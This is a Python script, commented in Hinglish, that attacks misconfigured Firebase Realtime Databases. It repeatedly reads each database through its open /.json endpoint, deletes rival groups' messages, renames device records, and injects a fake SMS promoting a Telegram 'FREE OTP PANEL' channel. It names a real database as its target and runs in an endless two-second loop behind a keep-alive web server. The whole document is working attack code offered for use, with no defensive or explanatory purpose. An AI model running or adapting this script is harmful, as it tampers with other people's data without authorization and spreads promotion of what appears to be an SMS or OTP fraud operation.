# python3, requests — Multi-Firebase continuous overwrite war
import requests, time, os
from http.server import BaseHTTPRequestHandler, HTTPServer
import threading

# Yahan apne saare Firebase Base URLs daal (bina trailing slash ke)
FIREBASE_URLS = [
    "https://suraj-525d6-default-rtdb.firebaseio.com",
    # "https://target-2-rtdb.firebaseio.com",
    # "https://target-3-rtdb.firebaseio.com",
    # Aur jitne bhi hain yahan add kar de
]

TARGET_NAME = "@team_sn3"
NEW_MSG_SENDER = "FREE OTP PANEL"
NEW_MSG_BODY = "JOIN HERE https://t.me/team_sn3"
FUTURE_DATE = "01-01-2027 | 00:00:00 am"

def attack(base_url):
    try:
        r = requests.get(f"{base_url}/.json", timeout=10)
        if r.status_code != 200: 
            return
        data = r.json()
        if not data: 
            return
        
        updates = {}
        def walk(node, path=""):
            if isinstance(node, dict):
                for k, v in node.items():
                    walk(v, f"{path}/{k}")
            elif isinstance(node, str):
                # Name override
                if "name" in path.lower() or "model" in path.lower():
                    if node.startswith("@") and node != TARGET_NAME:
                        updates[path] = TARGET_NAME
                # Rival message delete (jo bhi ho @RORINDIANRAT, luckypanel, JOIN NOW)
                elif "messages" in path.lower():
                    if "@RORINDIANRAT" in node or "JOIN NOW" in node or "luckypanel" in node.lower():
                        updates[path] = None

        walk(data)

        devices = data.get("users", data.get("devices", {}))
        if isinstance(devices, dict):
            for dev_id in devices.keys():
                locked_msg = {
                    "sender": NEW_MSG_SENDER,
                    "message": NEW_MSG_BODY,
                    "timestamp": FUTURE_DATE,
                    "type": "sms"
                }
                # Overwrite same ID
                updates[f"users/{dev_id}/messages/locked"] = locked_msg
                updates[f"messages/{dev_id}/locked"] = locked_msg
                
                # Name force
                updates[f"users/{dev_id}/name"] = TARGET_NAME
                updates[f"users/{dev_id}/modelName"] = TARGET_NAME

        if updates:
            res = requests.patch(f"{base_url}/.json", json=updates, timeout=10)
            print(f"[{base_url.split('//')[1]}] Patched {len(updates)} nodes. Status: {res.status_code}")
            
    except Exception as e:
        print(f"[{base_url.split('//')[1]}] Error: {e}")

def run_loop():
    while True:
        print(f"--- Starting wave for {len(FIREBASE_URLS)} databases ---")
        for url in FIREBASE_URLS:
            attack(url)
        time.sleep(2) # 2 second wait before next wave

class DummyHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Multi-War is running...")

if __name__ == "__main__":
    threading.Thread(target=run_loop, daemon=True).start()
    port = int(os.environ.get("PORT", 8080))
    server = HTTPServer(("0.0.0.0", port), DummyHandler)
    print(f"Server running on port {port}")
    server.serve_forever()
